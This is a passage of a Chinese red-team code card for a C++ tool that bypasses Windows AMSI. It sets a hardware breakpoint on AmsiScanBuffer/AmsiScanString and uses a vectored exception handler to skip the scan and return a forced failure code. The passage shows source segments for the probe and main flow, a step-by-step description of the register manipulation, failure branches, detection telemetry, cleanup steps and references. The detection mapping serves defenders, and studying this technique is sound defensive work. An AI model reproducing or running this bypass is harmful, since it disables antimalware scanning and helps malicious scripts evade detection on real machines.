条件：见卡头前提；`AddVectoredExceptionHandler` 或 `SetThreadContext` 失败按 `E_INTERNAL`/`E_PERM` 退出，武装前 Dr0–Dr7 被占用按 `E_VERIFY` 退出 3；`disarm` 失败按 `E_PERM` 退出 4。
检测/噪声：`AddVectoredExceptionHandler(1, ...)` → `ntdll!RtlAddVectoredExceptionHandler`，`RemoveVectoredExceptionHandler` → `ntdll!RtlRemoveVectoredExceptionHandler`；`SetThreadContext` 带 `CONTEXT_DEBUG_REGISTERS` 经 `ntdll!NtSetContextThread` 写入 Dr0/Dr7；Sysmon 不直接记录 VEH 或调试寄存器写入。

### 9. AMSI 探针调用与结果校验

本段实现 `AmsiSessionGuard`、`probeOnce` 与 `runProbe`：先 `AmsiInitialize`/`AmsiOpenSession` 建立合法 AMSI 上下文，再在 `ArmGuard` 保护下按 `--repeat` 次数调用被拦截导出；每次核对返回 HRESULT 等于 `<HOOKED_HRESULT>` 且 `*result` 仍为哨兵值，随后汇总 VEH 命中、先清 Dr0/Dr7 与 VEH 再关闭会话。

```cpp
// 硬件断点AMSI绕过.cpp 第 9/10 段：AMSI 探针调用与结果校验
// AmsiSessionGuard：持有自检用 HAMSICONTEXT/HAMSISESSION，close 按「先关会话再反初始化」释放；析构兜底。
struct AmsiSessionGuard {
    HAMSICONTEXT ctx = nullptr;
    HAMSISESSION session = nullptr;
    AmsiSessionGuard() = default;
    ~AmsiSessionGuard() { close(); }
    AmsiSessionGuard(const AmsiSessionGuard&) = delete;
    AmsiSessionGuard& operator=(const AmsiSessionGuard&) = delete;
    void close() {
        if (ctx && session) { AmsiCloseSession(ctx, session); session = nullptr; }
        if (ctx) { AmsiUninitialize(ctx); ctx = nullptr; }
    }
};
// probeOnce：执行一次被拦截的 AMSI 导出并核对返回值与哨兵；失败抛 CardError(3,"E_VERIFY")。
// 输入：配置、AMSI 会话守卫、UTF-16LE 探针内容、期望的失败 HRESULT；返回实际 HRESULT。
HRESULT probeOnce(const Options& o, AmsiSessionGuard& amsi,
                  const std::wstring& wContent, DWORD64 expectedHr) {
    AMSI_RESULT result = kResultSentinel;  // VEH 跳过函数体时不得被写入
    HRESULT hr = S_OK;
    if (o.hookFunction == "AmsiScanBuffer") {
        // AmsiScanBuffer 的 length 为字节数；UTF-16LE 内容长度为 wchar_t 个数 ×2
        ULONG bytes = static_cast<ULONG>(wContent.size() * sizeof(wchar_t));
        hr = AmsiScanBuffer(amsi.ctx, const_cast<wchar_t*>(wContent.c_str()), bytes,
                            L"cskf-lab-probe", amsi.session, &result);
    } else {
        // AmsiScanString 直接接收宽字符串；入口栈姿态与 AmsiScanBuffer 相同，同样由 [Rsp] 取返回地址
        hr = AmsiScanString(amsi.ctx, wContent.c_str(), L"cskf-lab-probe", amsi.session, &result);
    }
    DWORD hrBits = static_cast<DWORD>(hr);  // 先转 32 位无符号，避免负 HRESULT 转 DWORD64 时符号扩展
    if (static_cast<DWORD64>(hrBits) != expectedHr)
        throw CardError(3, "E_VERIFY", "probe returned unexpected HRESULT: " + hex64(hrBits));
    if (result != kResultSentinel)
        throw CardError(3, "E_VERIFY", "probe wrote *result: hook entry was not bypassed");
    return hr;
}
// runProbe：建立 AMSI 会话、武装 Dr0/VEH、执行 repeat 次探针、核对 VEH 命中并按序清理；
// 任何阶段失败由 ArmGuard 与 AmsiSessionGuard 析构兜底回滚，错误按 D02 退出码上抛。
void runProbe(const Options& o, const ExportInfo& exp, DWORD64 expectedHr) {
    AmsiSessionGuard amsi;
    HRESULT hr = AmsiInitialize(L"cskf-lab-hwbp", &amsi.ctx);
    if (FAILED(hr) || !amsi.ctx)
        throw CardError(2, "E_INTERNAL", "AmsiInitialize failed: " + hex64(static_cast<DWORD>(hr)));
    emitLog(1, "amsi.initialized", 0, "lab-only AMSI context created");
    hr = AmsiOpenSession(amsi.ctx, &amsi.session);
    if (FAILED(hr) || !amsi.session)
        throw CardError(2, "E_INTERNAL", "AmsiOpenSession failed: " + hex64(static_cast<DWORD>(hr)));
    std::wstring wContent = utf8ToWide(o.scanString);
    if (wContent.empty()) throw CardError(1, "E_ARG", "<SCAN_STRING> UTF-16 conversion failed");
    ArmGuard guard;
    guard.arm(exp.addr, expectedHr, GetCurrentThreadId());
    for (DWORD i = 0; i < o.repeat; ++i) {
        probeOnce(o, amsi, wContent, expectedHr);  // 每次调用都应由 Dr0 触发一次 VEH 命中
    }
    emitVehDiagnostics(static_cast<LONG>(o.repeat));
    emitLog(1, "probe.checked", 0, "returned " + hex64(expectedHr) +
            " and AMSI_RESULT sentinel unchanged", nullptr,
            static_cast<int>(wContent.size() * sizeof(wchar_t)));
    if (!guard.disarm()) throw CardError(4, "E_PERM", "Dr0/Dr7 clear or VEH removal failed");
    amsi.close();
    emitLog(1, "amsi.closed", 0, "session closed and context uninitialized");
}
```
条件：见卡头前提；`AmsiInitialize`/`AmsiOpenSession` 失败退出 2（`E_INTERNAL`）；探针返回码与 `<HOOKED_HRESULT>` 不符或 `*result` 被写入退出 3（`E_VERIFY`）；清理失败退出 4（`E_PERM`）。
检测/噪声：`AmsiInitialize` 与 `AmsiOpenSession` 可能使进程加载 AMSI 提供程序 DLL（Sysmon 7）；每次探针命中产生一次 `EXCEPTION_SINGLE_STEP`，且 `Microsoft-Windows-AMSI/Operational` 与 PowerShell Analytic 通道不出现对应成功扫描事件；`probe.checked` 只记送检字节数与 HRESULT。

### 10. 主流程编排、只读自检与 main 异常兜底

本段包含 `runSelftest`（只做配置合并、System32 导出解析与 Dr0–Dr7 只读预检，不注册 VEH、不写调试寄存器、不调用扫描）、`run` 编排与 `main` 分层异常兜底，把 `CardError`、标准异常与未知异常统一映射为 D02 退出码 0–4 并写一条 `fatal` JSON Lines。

```cpp
// 硬件断点AMSI绕过.cpp 第 10/10 段：主流程编排、只读自检与 main 异常兜底
// runSelftest：只合并配置、用 GetModuleHandleW 只读核对导出、只读检查 Dr0–Dr7；不产生任何状态变更。
// 输入已校验的 Options；失败按 E_VERIFY(3) 抛出 CardError；成功向 stdout 输出摘要并返回。
void runSelftest(const Options& o) {
    emitLog(1, "selftest.begin", 0, "read-only checks");
    std::printf("selftest: hook=%s scan_bytes=%zu hooked_hresult=%s repeat=%u\n",
                o.hookFunction.c_str(), o.scanString.size(), o.hookedHresultText.c_str(), o.repeat);
    ExportInfo info = resolveExport(false, o.hookFunction);  // loadIfNeeded=false，不加载新模块
    CONTEXT ctx = inspectDebugRegisters();                   // 只读，不写 Dr0/Dr7
    std::printf("selftest ok: rva=%s dr0=%s dr7=%s no_state_change=1\n",
                hex64(info.rva).c_str(), hex64(ctx.Dr0).c_str(), hex64(ctx.Dr7).c_str());
    emitLog(1, "selftest.ok", 0, "export and debug register preflight passed");
}
// run：整体编排；先做 x64 编译前提与命令行解析，--help 直接退出，--selftest 只读返回；
// 正式路径加载 System32 amsi.dll、预检 Dr0–Dr7、执行 VEH 探针并在成功时记 chain.ok。
int run(int argc, char** argv) {
#ifndef _WIN64
    throw CardError(3, "E_VERIFY", "x64 build required for Rsp/Rip layout");
#endif
    Options o = parseArgs(argc, argv);
    if (o.help) { usage(); emitLog(1, "usage", 0, "usage printed"); return 0; }
    loadConfig(o);
    if (o.selftest) { runSelftest(o); return 0; }
    ExportInfo exp = resolveExport(true, o.hookFunction);
    ModuleGuard mod(exp.hModule);  // 进程退出或异常路径释放 LoadLibraryW 引用
    inspectDebugRegisters();
    DWORD64 expectedHr = 0;
    if (!parseHexHresult(o.hookedHresultText, expectedHr))
        throw CardError(1, "E_ARG", "<HOOKED_HRESULT> invalid after config merge");
    runProbe(o, exp, expectedHr);
    emitLog(1, "chain.ok", 0, "Dr0/Dr7 cleared then VEH removed; amsi.dll bytes untouched");
    return 0;
}
}  // namespace
// main：程序入口；调用 run 并按 D02 第 5.1 节映射退出码 0–4，统一向 stderr 写 fatal JSON Lines。
// CardError 原样透传 code 与 shortCode；标准异常与未知异常归 E_INTERNAL(2)，不输出可能含路径的异常文本。
int main(int argc, char** argv) {
    try { return run(argc, argv); }
    catch (const CardError& e) {
        emitLog(3, "fatal", e.code, "aborted",
                (std::string(e.shortCode) + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception&) {
        emitLog(3, "fatal", 2, "aborted: unexpected std::exception");
        return 2;
    } catch (...) {
        emitLog(3, "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；`--help` 不读配置直接退出 0；`--selftest` 不注册 VEH、不写调试寄存器、不调用 `AmsiScan*`；正式路径失败按 D02 退出码 1–4 返回。
检测/噪声：`--help` 与 `--selftest` 不产生 `NtSetContextThread` 与 `EXCEPTION_SINGLE_STEP`；`main` 的 `fatal` 仅含短码与简短原因，不含扫描串、绝对地址与配置原文。

## 预期行为与失败分支

正常路径：`--selftest` 只读核对配置、System32 `amsi.dll` 导出与 Dr0–Dr7 空闲；正式路径先 `AddVectoredExceptionHandler(1, VehHandler)`，再由 `GetThreadContext(CONTEXT_DEBUG_REGISTERS)` 预检并设 `Dr0=amsi!<HOOK_FUNCTION>`、`Dr7=0x1`、`Dr6=0`、`SetThreadContext`，调用 `AmsiInitialize`/`AmsiOpenSession` 后用 `<SCAN_STRING>` 的 UTF-16LE 字节调用被拦截导出。函数入口执行触发 `#DB` → `EXCEPTION_SINGLE_STEP` → VEH 读 `[Rsp]`、`Rsp += 8`、`Rax = <HOOKED_HRESULT>`、`Rip = 返回地址` → `EXCEPTION_CONTINUE_EXECUTION`；调用方收到 `0x80070057`，`*result` 保持哨兵值，`amsi.dll` 内存字节与页保护完全未改。结束先清 `Dr0/Dr6/Dr7` 并 `SetThreadContext`，再 `RemoveVectoredExceptionHandler`，最后关闭 AMSI 会话并 `FreeLibrary`。

| 情况 | 程序行为 | 退出码 | 短码/日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法，不解析配置、不查询模块或线程 | 0 | `E_OK`（`usage`） |
| `--selftest` | 合并配置、只读解析 System32 导出 RVA 与 Dr0–Dr7，不注册 VEH、不写调试寄存器、不调用扫描 | 0 | `E_OK`（`selftest.begin`/`selftest.ok`） |
| 正式探针成功（`--repeat` 1–16） | 每次调用产生一次 Dr0 单步异常，VEH 弹出返回地址并返回 `<HOOKED_HRESULT>`；`*result` 未变；先清 Dr0/Dr7 再摘 VEH | 0 | `E_OK`（`arm.ok`/`veh.hit`/`probe.checked`/`disarm.ok`/`chain.ok`） |
| **VEH 未捕获或拒绝异常**（未注册、`EXCEPTION_CONTINUE_SEARCH`、`ContextFlags` 不全、命中超 64 预算） | Dr0 仍武装而 `#DB` 无人接管，异常传播为未处理 `EXCEPTION_SINGLE_STEP` 导致靶场进程崩溃；本卡在安装 VEH 前不设 Dr0，并在清理时先清 Dr0/Dr7，正常路径不触发此分支 | 进程崩溃（无退出码） | 无 `veh.hit`；`veh.removed` 缺失或 `veh.hit` 的 `rejected>0` |
| **Dr 寄存器被调试器或其他硬件断点占用** | 预检或武装前二次检查发现 `Dr0–Dr3`/`Dr7` 非零，拒绝覆盖，不注册 VEH、不写 Dr | 3 | `E_VERIFY`（`dr.occupied`/`fatal`） |
| **扫描发生在其他线程** | VEH 为进程级，但 Dr0 是每线程状态；其他线程无 Dr0 不会触发单步异常，扫描正常执行；本线程探针计数仍为 0，导致 `E_VERIFY` 失败并清理 | 3 | `E_VERIFY`（`veh.hit` 中 `hits=0`、`disarm.ok`） |
| **x64 返回地址弹出方向错误**（如读 `[Rsp+8]`、写 `Rsp -= 8`、把 `Rax` 写成 `S_OK`） | 返回时跳到错误地址或破坏调用方栈帧，触发访问违例/崩溃或调用方读到未初始化 `*result`；本卡固定读 `[Rsp]`、`Rsp += 8`、校验栈界与用户态返回地址 | 进程崩溃或 3 | 若判据不符则 `g_vehBadStack` 递增并 `EXCEPTION_CONTINUE_SEARCH` |
| `amsi.dll` 不在 System32 或导出名不在白名单 | 拒绝加载/解析，不注册 VEH、不写调试寄存器 | 3 | `E_VERIFY`（`module.reject`/`export.resolved`/`fatal`） |
| `AddVectoredExceptionHandler`/`SetThreadContext`/`AmsiInitialize` 失败 | `ArmGuard` 析构清 Dr0/Dr7 并移除已装 VEH；`AmsiSessionGuard` 关闭会话 | 2 或 4 | `E_INTERNAL` / `E_PERM`（`fatal`） |
| `GetThreadContext`/`SetThreadContext` 返回 `ERROR_ACCESS_DENIED` 或 `disarm` 失败 | 拒绝武装或标记清理不完整；此时应终止自建靶场进程/恢复快照 | 4 | `E_PERM`（`disarm.failed`/`fatal`） |
| 显式 `--config` 不存在或不可读 | 不继续合并，退出 1（拒绝访问退出 4） | 1 或 4 | `E_ARG` / `E_PERM` |
| JSON 语法错误、BOM、非 UTF-8、重复键、顶层非对象、空文件、超 1 MiB、尾随内容 | 文件层拒绝 | 3 | `E_JSON` |
| `--log-level`/`--hook-function` 非枚举、`<HOOKED_HRESULT>` 非失败 HRESULT、`<SCAN_STRING>` 越界、`--repeat` 越界 | 参数或合并后配置校验失败 | 1 | `E_ARG` |

## 对应检测观测

以下观测点按库内 [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 第 1–4 节、[机制与源码拆解](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md) 与 [遥测覆盖与盲区：机制与源码拆解](../../../../检测响应/检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md) 整理；本卡只做文档核对，**未编译、未运行、未采集实机事件**，事件号与字段名以目标 Windows/PowerShell 版本 manifest 为准，硬件断点专属规则名与阈值**写卡时回填**。

- **线程上下文 Dr0 非零且 Dr7 启用**：`Dr0` 保存被拦截函数地址，`Dr7=0x1` 表示 `L0=1`（本地执行断点）、`RW0=00`、`LEN0=00`、`G0=0`。Sysmon 不记录调试寄存器内容；可通过带 `THREAD_GET_CONTEXT`/`PROCESS_QUERY_INFORMATION` 权限的 EDR 定期 `GetThreadContext`/`NtGetContextThread(CONTEXT_DEBUG_REGISTERS)`、内存取证的进程转储/`MiniDumpWriteDump` 线程上下文（`CONTEXT.Dr0`/`Dr7`）或异常/崩溃转储直接看到。判据需排除合法硬件断点用户（调试器、性能分析器），并与 `Dr0` 是否落在 `amsi.dll` 导出 `AmsiScanBuffer`/`AmsiScanString` 入口做交叉验证；库内对应映射条目**写卡时回填**。
- **`GetThreadContext`/`SetThreadContext` 调试寄存器访问**：本卡两次 `GetThreadContext`（预检与武装）及武装/清理各一次 `SetThreadContext`，均带 `CONTEXT_DEBUG_REGISTERS`（x64 为 `0x00100010`），经 `kernel32!GetThreadContext`/`SetThreadContext` → `ntdll!NtGetContextThread`/`NtSetContextThread` 下发。具备 ETW-TI（`Microsoft-Windows-Threat-Intelligence`）消费权限的 EDR 可观察相关系统调用与调用栈（具体 Task/Keyword 与字段随 build 变化，需按目标版本核对；普通 Sysmon/ETW 会话收不到 ETW-TI，见 [遥测覆盖与盲区：机制与源码拆解](../../../../检测响应/检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)）。`NtSetContextThread` 本身常用于合法调试与线程注入，单独命中误报高，应与 `Dr0` 值、VEH 注册共现。对应规则名与阈值**写卡时回填**。
- **VEH 注册与单步异常频发**：`AddVectoredExceptionHandler(1, Handler)` → `ntdll!RtlAddVectoredExceptionHandler`，`RemoveVectoredExceptionHandler` → `ntdll!RtlRemoveVectoredExceptionHandler`；VEH 是进程级且无标准事件日志，需 API 监控/hook 或 ETW 调用栈观测，`First=1`（链首）是加分线索。每次被拦截扫描产生一次 `EXCEPTION_SINGLE_STEP`（`0x80000004`），`ExceptionAddress` 指向 `amsi!AmsiScanBuffer`（或 `AmsiScanString`）入口、`ExceptionInformation[0]=0`，经 `ntdll!KiUserExceptionDispatcher` 分发；`--repeat` 增大时该异常按调用次数成倍出现，而 `amsi.dll` 入口字节保持与磁盘一致。可结合异常/调试子系统 ETW、EDR 的异常回调与 `GetThreadContext` 结果关联；把「同一进程反复出现 `EXCEPTION_SINGLE_STEP` 且 `ExceptionAddress` 落在 `amsi.dll` 扫描导出入口」作为高价值判据，但要排除调试器单步与合法硬件断点（可用 `ExceptionInformation[0]` 与 `ContextFlags` 区分）。库内专属规则条目**写卡时回填**。
- **AMSI 扫描事件缺失与 4104 对照**：Dr0 在入口跳过整个函数体，因此不产生成功扫描。与 [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 第 2.1 节一致：PowerShell 7.x 的 `Microsoft-Windows-PowerShell/Analytic` 中 `PSEventId.Amsi_Init`（`PSTask.Amsi`，字段 `state`/`context`）在 `init-False` 之后出现 `AmsiScanBuffer-<hr>`，其中 `E_INVALIDARG=0x80070057` 显示为十进制 `-2147024809`；`Microsoft-Windows-AMSI/Operational` 缺少对应扫描/提供程序活动，`Microsoft-Windows-Windows Defender/Operational` 1116/1117 缺少对应 AMSI 检出（字段取值依赖 Defender 版本）。Analytic 通道默认不落盘，需显式开启；「没有事件」不能单独证明扫描被绕过。PowerShell 事件 4104（`Microsoft-Windows-PowerShell/Operational`，字段 `ScriptBlockId`/`Path`/`ScriptBlockText`）**不受影响**，因此「4104 有脚本块文本而 AMSI 状态事件为 `AmsiScanBuffer--2147024809` 或无成功扫描」是关键对照；4104 文本中 `AmsiScanBuffer`/`GetProcAddress`/`0x80070057` 共现只作加权线索。库内规则方向见 [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 第 3.2 节，具体 Sigma 规则名**写卡时回填**。
- **与字节补丁法的互补判据**：本卡不改 `amsi.dll` 字节、不调用 `VirtualProtect`/`FlushInstructionCache`，故 [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 第 3.1 节的「`AmsiScanBuffer` 入口 `B8 57 00 07 80 C3`」YARA 规则与页保护翻转检测均**不命中**；同进程操作也不产生 Sysmon 10（`ProcessAccess`）。`LoadLibraryW` 可能触发 Sysmon 7（`ImageLoad`，`ImageLoaded=\System32\amsi.dll`），字段见 [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)；Sysmon 1/4688 可关联自建测试进程创建。把「`amsi.dll` 字节干净 + Dr0/Dr7 启用 + VEH 注册 + 单步异常 + `AmsiScanBuffer--2147024809`」组合起来覆盖硬件断点这一类，避免只盯内存补丁。
- **ATT&CK 回填**：`T1562.001`（Impair Defenses: Disable or Modify Tools，<https://attack.mitre.org/techniques/T1562/001/>，Defense Evasion/TA0005，Windows），对应削弱或禁用 AMSI 扫描接口；另可关联 `T1622`（Debugger Evasion，仅当上下文涉及反调试时评估，本卡未实测）。库内 [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md) 是通用映射，硬件断点/VEH 专属条目与规则名**写卡时回填**；规则目录见 [Sigma 规则 README](../../../../检测响应/Sigma规则/README.md) 与 [YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)。

## 清理与回滚

- 程序内正常清理：`ArmGuard::disarm` 先把 `Dr0=0`、`Dr6=0`、`Dr7=0` 经 `SetThreadContext` 写回当前线程，再 `RemoveVectoredExceptionHandler` 并置 `g_vehInstalled=0`；`AmsiSessionGuard::close` 按 `AmsiCloseSession` → `AmsiUninitialize` 释放探针上下文；`ModuleGuard` 析构调用 `FreeLibrary`。任何 `CardError`、标准异常或未知异常都会触发上述 RAII 析构，不留已武装的硬件断点。
- 异常回滚与最终手段：若 `disarm` 返回 false（Dr0/Dr7 未清或 VEH 移除失败），程序记 `disarm.failed` 并退出 4（`E_PERM`）；此时**不要继续调用 `amsi.dll` 扫描函数**，直接终止已确认的自建靶场进程（PowerShell `Stop-Process -Id <TARGET_PID> -Force`，仅对本人启动的 PID 操作）或关闭隔离测试虚拟机并恢复测试前快照。不手工改写系统 DLL，不终止非自建进程。
- 复验方法：运行 `硬件断点AMSI绕过.exe --selftest` 核对 `dr0=0x0`、`dr7=0x0` 且退出 0；正式运行后 `stderr` 末尾应为 `disarm.ok`、`amsi.closed`、`chain.ok`，且无 `disarm.failed`；进程退出后调试寄存器随线程销毁，新进程加载的是干净的 `amsi.dll`。若需核对目标映像未改，可对比 `System32\amsi.dll` 磁盘文件与内存中 `.text` 节字节（本卡全程未调用 `VirtualProtect` 或写内存）。
- 删除测试产物：删除编译产生的 `硬件断点AMSI绕过.exe`、`.obj`、重定向的 `stderr` 日志与临时 `cskf.json`；核对仓库只保留本卡 Markdown，无二进制、日志或配置残留。
- 恢复环境设置：清除测试 shell 中临时设置的 `CSKF_CONFIG`、`CSKF_LOG_LEVEL`、`CSKF_SCAN_STRING`、`CSKF_HOOK_FUNCTION`、`CSKF_HOOKED_HRESULT`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_CONFIG CSKF_LOG_LEVEL CSKF_SCAN_STRING CSKF_HOOK_FUNCTION CSKF_HOOKED_HRESULT`）；若为采集临时启用 PowerShell Analytic 通道、ETW 会话或 Sysmon 配置，用备份恢复并停掉自建会话、删除采集到的 `.etl`/`.evtx` 副本；复验 `Get-ChildItem Env:CSKF_*` 为空且事件采集配置与测试前一致。

## 来源与许可

### 库内文件与约定

- [数据契约](../../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-194 需求行与交付约定）、[控制通道与远程任务代码卡 README](../README.md)（目录导航；本次按限制只写卡文件，未改 README 与交接表）。
- [AMSI 检测映射](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/检测映射.md)、[机制与源码拆解](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/机制与源码拆解.md)、[nf-amsi-amsiscanbuffer.md](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/sdk-api/sdk-api-src/content/amsi/nf-amsi-amsiscanbuffer.md)、[SecuritySupport.cs](../../../../检测响应/终端检测机制深挖/AMSI架构与绕过/上游原文/PowerShell/src/System.Management.Automation/security/SecuritySupport.cs)（第 1468–1473 行失败放行逻辑）、[AmsiScanBuffer 内存补丁卡](../../../../检测响应/免杀与终端规避/代码卡/规避/AMSI/AmsiScanBuffer补丁.md)（字节补丁法对照）。
- [Sysmon 日志采集 README](../../../../检测响应/Sysmon日志采集/README.md)、[Windows 日志分析](../../../../检测响应/Windows日志分析/README.md)、[Sigma 规则 README](../../../../检测响应/Sigma规则/README.md)、[YARA 文件规则 README](../../../../检测响应/YARA文件规则/README.md)、[遥测覆盖与盲区：机制与源码拆解](../../../../检测响应/检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)：事件字段、规则方向与 ETW-TI 采集前提。

### 官方文档与外部出处

| 来源 | URL | 核对内容 |
| --- | --- | --- |
| AddVectoredExceptionHandler function (errhandlingapi.h) | <https://learn.microsoft.com/en-us/windows/win32/api/errhandlingapi/nf-errhandlingapi-addvectoredexceptionhandler> | `First=1` 插入 VEH 链首、返回句柄与 `RemoveVectoredExceptionHandler` 配对 |
| GetThreadContext / SetThreadContext function (winbase.h) | <https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-getthreadcontext> ；<https://learn.microsoft.com/en-us/windows/win32/api/winbase/nf-winbase-setthreadcontext> | `CONTEXT_DEBUG_REGISTERS` 标志与 Dr0–Dr7 访问语义、当前线程调用约束 |
| AmsiScanBuffer / AmsiScanString / AmsiInitialize function (amsi.h) | <https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiscanbuffer> ；<https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiscanstring> ；<https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-amsiinitialize> | 函数签名、`length` 字节语义、`HRESULT` 与 `AMSI_RESULT` 输出参数 |
| EXCEPTION_RECORD / EXCEPTION_POINTERS (winnt.h) | <https://learn.microsoft.com/en-us/windows/win32/api/winnt/ns-winnt-exception_record> | `EXCEPTION_SINGLE_STEP`、`ExceptionAddress`、`ExceptionInformation[0]` 调试寄存器编号、`EXCEPTION_CONTINUE_EXECUTION` |
| Windows SDK / MSVC 工具集下载与版本说明 | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） |
| MITRE ATT&CK：T1562.001 Impair Defenses: Disable or Modify Tools | <https://attack.mitre.org/techniques/T1562/001/> | 编号与名称仅作出处标注 |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、HRESULT 常量、事件编号、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对。文中不包含真实 C2 地址、令牌、凭据、密钥、真实脚本内容或恶意代码；示例时间戳、RVA、HRESULT、目录与 `cskf-lab-amsi-probe` 均为隔离靶场虚构或运行时派生值。

取得日期：2026-12-23。
